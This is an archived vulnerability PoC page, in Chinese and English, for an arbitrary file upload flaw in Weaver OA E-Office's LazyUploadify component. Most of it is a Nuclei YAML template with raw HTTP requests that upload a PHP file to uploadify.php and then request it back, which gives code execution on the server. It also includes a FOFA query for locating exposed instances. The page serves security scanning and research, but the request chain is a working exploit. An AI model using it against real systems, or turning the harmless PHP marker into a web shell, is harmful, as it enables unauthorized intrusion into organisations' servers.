---
title: 'weaver-lazyuploadify-file-upload: OA E-Office LazyUploadify - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: OA E-Office LazyUploadify
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-lazyuploadify-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/qs0bT3c2mrs6NsovCMZNmpOENng6OnoiAg8OdYvq0wI8cKSs_6gCcbv-UIEcd-DNjzJz6V0AJ6G_KoQFWYfWV9-bzpZwsYJmYr157ElS5RHFZWfvayBv4BtD
references:
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://s4e.io/tools/oa-e-office-lazyuploadify-arbitrary-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2023-2648
- https://vuldb.com/vuln/228777
- https://github.com/advisories/GHSA-p87m-68pc-hg94
- https://github.com/w-digital-scanner/w9scan/blob/master/plugins/weaver_oa/2158.py
- https://s4e.io/tools/e-office-arbitrary-file-upload
- https://vulners.com/nuclei/NUCLEI:CVE-2023-2648
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://mygit.osfipin.com/release/121573780
---

# weaver-lazyuploadify-file-upload: OA E-Office LazyUploadify - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qs0bT3c2mrs6NsovCMZNmpOENng6OnoiAg8OdYvq0wI8cKSs_6gCcbv-UIEcd-DNjzJz6V0AJ6G_KoQFWYfWV9-bzpZwsYJmYr157ElS5RHFZWfvayBv4BtD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OA E-Office LazyUploadify
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OA E-Office LazyUploadify is vulnerable to arbitrary file upload.

## PoC

```yaml
id: weaver-lazyuploadify-file-upload

info:
  name: OA E-Office LazyUploadify - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: OA E-Office LazyUploadify is vulnerable to arbitrary file upload.
  reference:
    - https://github.com/w-digital-scanner/w9scan/blob/master/plugins/weaver_oa/2158.py
  classification:
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 3
    fofa-query: app="泛微-EOffice"
  tags: weaver,e-office,intrusive,rce,file-upload,vuln
variables:
  filename: "{{to_lower(rand_base(5))}}"
  string: "weaver-lazyuploadify-file-upload"

http:
  - raw:
      - |
        GET /general/weibo/javascript/LazyUploadify/uploadify.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /general/weibo/javascript/LazyUploadify/uploadify.php HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
        Accept: */*
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryjetvpuye
        Accept-Encoding: gzip

        ------WebKitFormBoundaryjetvpuye
        Content-Disposition: form-data; name="Filedata"; filename="{{filename}}.php"
        Content-Type: application/octet-stream

        <?php echo md5("{{string}}");unlink(__FILE__);?>
        ------WebKitFormBoundaryjetvpuye--
      - |
        GET /attachment/{{attachmentID}}/{{attachmentName}} HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: attachmentID
        internal: true
        group: 1
        regex:
          - "attachmentID\":(.*?),"

      - type: regex
        name: attachmentName
        internal: true
        group: 1
        regex:
          - "attachmentName\":\"(.*?)\","

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "contains(body_2, 'attachmentID') && contains(body_2, 'attachmentName')"
        condition: and

      - type: word
        part: body_3
        words:
          - '{{md5(string)}}'
# digest: 4a0a0047304502210087ea661a413b2905dd448f9bbbaa1ac3c0ade512443a3651663e6a42864ec5890220363d3ef62f38d626f635298ebcd23d71e5beeadac7e503421960b681bccee8cb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-lazyuploadify-file-upload-oa-e-office-lazyuploadify-arbitrary-file-upload.yaml`](../../pocs/2025/2025_weaver-lazyuploadify-file-upload-oa-e-office-lazyuploadify-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-lazyuploadify-file-upload.yaml
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://s4e.io/tools/oa-e-office-lazyuploadify-arbitrary-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2023-2648
- https://vuldb.com/vuln/228777
- https://github.com/advisories/GHSA-p87m-68pc-hg94
- https://github.com/w-digital-scanner/w9scan/blob/master/plugins/weaver_oa/2158.py
- https://s4e.io/tools/e-office-arbitrary-file-upload
- https://vulners.com/nuclei/NUCLEI:CVE-2023-2648
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://mygit.osfipin.com/release/121573780
